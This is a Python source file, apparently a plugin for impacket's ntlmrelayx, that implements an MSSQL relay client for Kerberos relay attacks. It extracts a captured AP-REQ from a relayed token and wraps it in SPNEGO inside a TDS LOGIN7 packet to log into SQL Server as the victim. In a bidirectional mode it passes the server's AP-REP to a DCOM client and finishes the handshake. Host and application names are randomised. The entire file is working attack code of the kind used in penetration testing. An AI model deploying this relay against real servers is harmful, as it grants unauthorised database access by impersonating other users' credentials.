import random
import string
import threading
import time

from impacket import LOG
from impacket.examples.ntlmrelayx.clients import ProtocolClient
from impacket.spnego import SPNEGO_NegTokenInit, SPNEGO_NegTokenResp, TypesMech
from impacket.tds import (
    MSSQL,
    DummyPrint,
    TDS_ENCRYPT_REQ,
    TDS_ENCRYPT_OFF,
    TDS_PRE_LOGIN,
    TDS_LOGIN,
    TDS_INIT_LANG_FATAL,
    TDS_ODBC_ON,
    TDS_INTEGRATED_SECURITY_ON,
    TDS_LOGIN7,
    TDS_SSPI,
    TDS_LOGINACK_TOKEN,
    TDS_ERROR_TOKEN,
    TDS_INFO_TOKEN,
    TDS_SSPI_TOKEN,
)

try:
    from OpenSSL import SSL
except Exception:
    LOG.critical("pyOpenSSL is not installed, can't continue")

PROTOCOL_CLIENT_CLASS = "MSSQLRelayClient"


def _build_login_token(authdata):
    """Build the SPNEGO LOGIN7 token for bidirectional relay.

    Keep the original AP-REQ bytes (including mutual-required) so SQL returns
    an AP-REP. The DCOM client completes the handshake via the third leg.
    """
    raw = authdata["krbauth"]

    # Raw KrbRelay token: 60 <len> <KRB5 OID> 01 00 6e <AP-REQ>
    if raw[:1] == b"\x60":
        apreq_offset = raw.find(b"\x6e", 10)
        if apreq_offset == -1:
            LOG.error("MSSQL could not locate AP-REQ in relayed token")
            return raw
        apreq = raw[apreq_offset:]
    else:
        apreq = raw

    blob = SPNEGO_NegTokenInit()
    blob['MechTypes'] = [TypesMech['MS KRB5 - Microsoft Kerberos 5']]
    blob['MechToken'] = apreq
    token = blob.getData()

    LOG.debug("MSSQL built SPNEGO LOGIN7 token (%d bytes)", len(token))
    return token


class MYMSSQL(MSSQL):
    def __init__(self, address, port=1433, rowsPrinter=DummyPrint()):
        MSSQL.__init__(self, address, port, rowsPrinter)
        self.resp = None
        self.sessionData = {}

    def initConnection(self, authdata, kdc=None):
        self.connect()
        # This is copied from tds.py
        self.resp = self._negotiate_encryption()
        return self.doInitialActions(authdata, kdc)

    def doInitialActions(self, authdata, kdc=None):
        # Send the relayed GSSAPI token, clearing only mutual-required so SQL
        # can return LOGINACK directly in the one-shot flow.
        login = TDS_LOGIN()

        login["HostName"] = (
            "".join([random.choice(string.ascii_letters) for _ in range(8)])
        ).encode("utf-16le")
        login["AppName"] = (
            "".join([random.choice(string.ascii_letters) for _ in range(8)])
        ).encode("utf-16le")
        login["ServerName"] = self.server.encode("utf-16le")
        login["CltIntName"] = login["AppName"]
        login["ClientPID"] = random.randint(0, 1024)
        login["PacketSize"] = self.packetSize
        login["OptionFlags2"] = (
            TDS_INIT_LANG_FATAL | TDS_ODBC_ON | TDS_INTEGRATED_SECURITY_ON
        )
        login_token = _build_login_token(authdata)
        LOG.debug("MSSQL LOGIN7 SSPI token (%d bytes, head=%s)",
                  len(login_token), login_token[:16].hex())
        login["SSPI"] = login_token
        login["Length"] = len(login.getData())

        self.sendTDS(TDS_LOGIN7, login.getData())

        # With ENCRYPT_OFF only the login packet is encrypted.
        if self.resp["Encryption"] == TDS_ENCRYPT_OFF:
            self.tlsSocket = None

        tds = self.recvTDS()
        self.replies = self.parseReply(tds["Data"])

        # Surface the real server reason instead of masking it as success.
        LOG.debug("MSSQL reply token IDs: %s",
                  [hex(k) for k in (self.replies or {})])
        for token_id, tokens in (self.replies or {}).items():
            for token in tokens:
                if token_id == TDS_SSPI_TOKEN and isinstance(token, bytes):
                    LOG.debug("MSSQL SSPI response (%d bytes): %s",
                              len(token), token[:64].hex())
                if token_id == TDS_ERROR_TOKEN:
                    LOG.error("MSSQL ERROR(%s): %s",
                              token["Number"],
                              bytes(token["MsgText"]).decode("utf-16le", errors="replace"))
                elif token_id == TDS_INFO_TOKEN:
                    LOG.info("MSSQL INFO(%s): %s",
                             token["Number"],
                             bytes(token["MsgText"]).decode("utf-16le", errors="replace"))
                elif token_id == TDS_LOGINACK_TOKEN:
                    LOG.info("MSSQL LOGINACK Interface=%s", token["Interface"])

        loginacks = self.replies.get(TDS_LOGINACK_TOKEN, []) if self.replies else []
        if not loginacks:
            LOG.error("MSSQL login rejected: no LOGINACK token in reply")
            return False

        # Interface == 1 means the login was accepted.
        return loginacks[0]["Interface"] == 1

    def initConnectionBidir(self, authdata, relay_session, kdc=None):
        """Bidirectional: send AP-REQ, get AP-REP, wait for final token, get LOGINACK."""
        self.connect()
        self.resp = self._negotiate_encryption()

        # Phase 1: Send LOGIN7 with AP-REQ
        login = TDS_LOGIN()
        login["HostName"] = (
            "".join([random.choice(string.ascii_letters) for _ in range(8)])
        ).encode("utf-16le")
        login["AppName"] = (
            "".join([random.choice(string.ascii_letters) for _ in range(8)])
        ).encode("utf-16le")
        login["ServerName"] = self.server.encode("utf-16le")
        login["CltIntName"] = login["AppName"]
        login["ClientPID"] = random.randint(0, 1024)
        login["PacketSize"] = self.packetSize
        login["OptionFlags2"] = (
            TDS_INIT_LANG_FATAL | TDS_ODBC_ON | TDS_INTEGRATED_SECURITY_ON
        )

        login_token = _build_login_token(authdata)
        LOG.debug("MSSQL LOGIN7 SSPI token (%d bytes, head=%s)",
                  len(login_token), login_token[:16].hex())
        login["SSPI"] = login_token
        login["Length"] = len(login.getData())

        self.sendTDS(TDS_LOGIN7, login.getData())

        if self.resp["Encryption"] == TDS_ENCRYPT_OFF:
            self.tlsSocket = None

        # Receive AP-REP from SQL (SSPI token 0xED)
        tds = self.recvTDS()
        data = tds["Data"]
        if isinstance(data, str):
            data = data.encode()
        self.replies = self.parseReply(data)

        # Impacket's parseReply() does not understand the TDS SSPI token
        # (0xED), so extract the AP-REP directly from the raw TDS payload.
        # Token layout: <B token-id> <H length> <payload>
        aprep = None
        pos = 0
        if isinstance(data, (bytes, bytearray)):
            data = bytes(data)
            # Find the SSPI (0xED) token. It is normally the first token.
            idx = data.find(b"\xed")
            if idx >= 0 and idx + 3 <= len(data):
                length = int.from_bytes(data[idx + 1:idx + 3], "little")
                body = data[idx + 3:idx + 3 + length]
                LOG.debug("MSSQL SSPI response body (%d bytes, head=%s)",
                          len(body), body[:16].hex())
                try:
                    resp = SPNEGO_NegTokenResp(body)
                    aprep = bytes(resp["ResponseToken"])
                except Exception as e:
                    LOG.debug("MSSQL could not decode SPNEGO response: %s", e)
                    aprep = body
        LOG.debug("MSSQL received AP-REP (%d bytes, head=%s)",
                  len(aprep) if aprep else 0,
                  aprep[:16].hex() if aprep else "")
        if aprep is None:
            LOG.debug("Raw TDS reply (%d bytes): %s", len(data), data[:64].hex())

        # Store AP-REP in relay session and signal
        relay_session['aprep'] = aprep
        relay_session['aprep_event'].set()

        # Phase 2: Wait for final token from DCOM client
        relay_session['final_token_event'].wait(timeout=30)
        final_token = relay_session.get('final_token')
        if not final_token:
            LOG.error("MSSQL timed out waiting for final token")
            return False

        # SQL speaks SPNEGO. The DCOM client normally returns a raw GSSAPI
        # token (0x6f AP-REP), so wrap it in a SPNEGO NegTokenResp when needed.
        sspi_token = bytes(final_token)
        if sspi_token[:1] == b"\x6f":
            resp = SPNEGO_NegTokenResp()
            resp["ResponseToken"] = sspi_token
            sspi_token = resp.getData()
        LOG.debug("MSSQL sending final SSPI token (%d bytes, head=%s)",
                  len(sspi_token), sspi_token[:16].hex())

        # Send final token as TDS SSPI
        self.sendTDS(TDS_SSPI, sspi_token)
        tds = self.recvTDS()
        self.replies = self.parseReply(tds["Data"])

        # Check for LOGINACK
        loginacks = self.replies.get(TDS_LOGINACK_TOKEN, []) if self.replies else []
        if not loginacks:
            LOG.error("MSSQL login rejected: no LOGINACK token in reply")
            for token_id, tokens in (self.replies or {}).items():
                for token in tokens:
                    if token_id == TDS_ERROR_TOKEN:
                        LOG.error("MSSQL ERROR(%s): %s",
                                  token["Number"],
                                  bytes(token["MsgText"]).decode("utf-16le", errors="replace"))
            relay_session['result'] = "FAIL"
            relay_session['done_event'].set()
            return False

        LOG.info("MSSQL LOGINACK Interface=%s", loginacks[0]["Interface"])
        relay_session['loginack'] = True
        return loginacks[0]["Interface"] == 1

    def close(self):
        return self.disconnect()


class MSSQLRelayClient(ProtocolClient):

    PLUGIN_NAME = "MSSQL"

    def __init__(
        self, serverConfig, targetHost, targetPort=1433, extendedSecurity=True
    ):
        ProtocolClient.__init__(
            self, serverConfig, targetHost, targetPort, extendedSecurity
        )

        self.extendedSecurity = extendedSecurity

        self.domainIp = None
        self.machineAccount = None
        self.machineHashes = None

    def initConnection(self, authdata, kdc=None):
        self.session = MYMSSQL(self.targetHost, self.targetPort)
        result = self.session.initConnection(authdata, kdc)
        if not result:
            LOG.error("MSSQL relay authentication failed for target %s:%s",
                      self.targetHost, self.targetPort)
        return result

    def initConnectionBidir(self, authdata, relay_session, kdc=None):
        self.session = MYMSSQL(self.targetHost, self.targetPort)
        return self.session.initConnectionBidir(authdata, relay_session, kdc)

    def keepAlive(self):
        # Don't know yet what needs to be done for TDS
        pass

    def killConnection(self):
        if self.session is not None:
            self.session.disconnect()
            self.session = None